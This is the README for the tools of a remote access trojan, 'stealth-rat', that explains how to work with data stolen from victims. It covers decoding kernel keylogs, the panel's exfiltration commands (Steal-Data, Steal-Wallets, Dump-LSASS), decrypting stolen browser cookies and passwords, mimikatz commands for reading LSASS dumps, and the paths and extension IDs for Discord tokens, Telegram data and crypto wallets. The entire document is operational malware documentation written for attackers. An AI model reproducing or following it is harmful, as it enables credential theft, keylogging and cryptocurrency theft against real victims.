# stealth-rat tools

Offline helpers for analyzing data exfiltrated by the panel. Files land in `panel-files\<agent>\` (agent = hostname-user).

## parse-klog.ps1 — decode kernel keylog

Decodes Set-1 scan codes written by the `rtkbd` driver to readable text.

```powershell
powershell -ExecutionPolicy Bypass -File stealth-rat\tools\parse-klog.ps1
powershell -ExecutionPolicy Bypass -File stealth-rat\tools\parse-klog.ps1 -Path .\panel-files\HOST-USER\klog.txt
```

- Default `-Path`: `C:\ProgramData\Runtime\klog.txt`. Missing file prints `klog not found: <path>`.
- Output goes to stdout; redirect with `> decoded.txt` if needed.
- PowerShell 5.1 compatible, no dependencies.

### Log format convention (for `rtkbd.c` / another agent)

- Hex bytes separated by whitespace, commas, or semicolons: `2A 23 17 AA 97 A3` or one per line `1E` / `0x1E`.
- Make code = 1-byte Set-1 scancode (`23` = H). Break code = scancode | `0x80` (`A3` = H released).
- **Log both make and break codes for modifiers** so shift/caps state can be tracked: `2A`/`AA` left shift, `36`/`B6` right shift, `3A` caps toggle (make only; `B8` ignored).
- Extended keys: `E0` prefix byte then scancode (`E0 48 E0 C8` = Up make/break). Combined 4-hex `E048` also accepted.
- Non-hex tokens are ignored. Avoid numeric timestamp prefixes: any 2- or 4-hex-digit token is parsed as scan code(s).
- Decoder: US layout; Caps XOR Shift for letters; `0E` backspace deletes previous output char; `1C` Enter → LF; `0F` Tab → tab; `39` Space; E0 nav keys emit `[UP] [DOWN] [LEFT] [RIGHT] [HOME] [END] [PGUP] [PGDN] [INS] [DEL] [PRTSC]`; E0 `1C` → LF; E0 `35` → `/`. Unmapped/numpad-plain codes skipped.

### Getting the log from the target

- Panel command box: `Get-KernelLog` — returns the last 4000 chars of `klog.txt` in chat and uploads the full file as `klog.txt` to `panel-files\<agent>\klog.txt` (panel preset: **Kernel log**). If the driver is not loaded it replies `no kernel log (load rtkbd.sys)`.
- Or run `Send-File 'C:\ProgramData\Runtime\klog.txt'` directly.
- Decode offline with `parse-klog.ps1 -Path panel-files\<agent>\klog.txt`.

## Browser cookies / logins

`Steal-Data` exfiltrates per profile: `Cookies`, `Logins` (`Login Data`), `WebData`, `History`, `LocalState` from Chrome/Edge/Brave/Opera, plus Firefox `cookies.sqlite`, `logins.json`, `key4.db`, `places.sqlite`, `formhistory.sqlite`. Names: `<Browser>_<Profile>_Cookies`, `<Browser>_<Profile>_LocalState`, `Firefox_<profile>_<file>`.

- Open SQLite files (copies) with DB Browser for SQLite. Cookies: `SELECT host_key,name,value,hex(encrypted_value) FROM cookies;`
- **Chrome/Edge/Brave v127+ (app-bound encryption):** `encrypted_value` starts with `v20` and cannot be decrypted with just the DPAPI key. Offline decryption needs app-bound keys (`app_bound_encrypted_key` in `Local State`, wrapped with system DPAPI + user DPAPI via the app-bound service). Use a host-side tool run on/for the target user context — e.g. **Chrome-Cookie-Decryptor** (or equivalent app-bound decryptor) — or decrypt on the target. Panel data (`Steal-Data`) + `Local State` feed these tools.
- Pre-v127: key = base64(`os_crypt.encrypted_key`) in `Local State`, strip `DPAPI` prefix, DPAPI-unprotect as the target user, then AES-256-GCM decrypt (nonce = bytes 3..14 of `encrypted_value`, `v10` prefix). DPAPI is user/machine-bound: decrypting on another PC needs the user's master key or the same host/user context.
- Logins (`Login Data`) `password_value` uses the same `os_crypt` scheme. Firefox: `key4.db` + `logins.json` with a Firefox decryptor.

## LSASS dump (admin)

`Dump-LSASS` writes a full dump via `comsvcs.dll MiniDump` to `panel-files\<agent>\lsass.dmp` (fails if LSASS is PPL-protected or AV blocks; needs admin).

```
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

## Wallet / Discord token files (already exfiltrated by `Steal-Wallets`)

- **Discord / Lightcord:**
  - `%APPDATA%\discord\Local Storage\leveldb\*.ldb|*.log` and `Local State` (also `discordcanary`, `Lightcord`) → files `Discord_<tag>_<file>`, `Discord_<tag>_LocalState`.
  - Tokens live in leveldb (`token` key); new Discord encrypts them with the `Local State` `os_crypt` key (DPAPI/AES-GCM) — use a Discord token decryptor or DPAPI+Local State.
- **Telegram:** `%APPDATA%\Telegram Desktop\tdata\key_datas` + `map*` → `Telegram_key_datas`, `Telegram_map*` (local passcode/key material; use a tdata decryptor).
- **Crypto wallets:**
  - Exodus: `%APPDATA%\Exodus\exodus.wallet\*` → `Exodus_*`
  - Electrum: `%APPDATA%\Electrum\wallets\*` → `Electrum_*`
  - Ethereum keystore: `%APPDATA%\Ethereum\keystore\*` → `EthereumKeystore_*`
  - Coinomi: `%LOCALAPPDATA%\Coinomi\Coinomi\wallets\*` → `Coinomi_*`
  - Browser extensions: `Local Extension Settings\<id>` for Chrome/Edge/Brave → `Chrome_Default_MetaMask_*`, `Chrome_Default_Phantom_*`, `Chrome_Default_Trust_*`, `Chrome_Default_Coinbase_*` (also `Profile_*`, Edge, Brave).
    - IDs: MetaMask `nkbihfbeogaeaoehlefnkodbefgpgknn`, Phantom `bfnaelmomeimhlpmgjnjophhpkkoljpa`, Trust `egjidjbpglichdcondbcbdnbeeppgdph`, Coinbase `hnlfapooohpdphnmwdomnodfbbllfbmh`.
    - LevelDB extension storage is encrypted with the browser's `Local State` key (from `Steal-Data`) + DPAPI; extract with a LevelDB reader + decryptor.

## Optional next tools

- `decrypt-chrome.ps1` (Local State + DPAPI, pre-v127 cookies/passwords)
- LevelDB Discord token extractor (reads `*.ldb`/`*.log`)
- Firefox `key4.db` + `logins.json` decryptor
- klog post-processor (chat-style timestamps / window titles via driver additions)
- Panel one-click download-all zip of `panel-files\<agent>\`
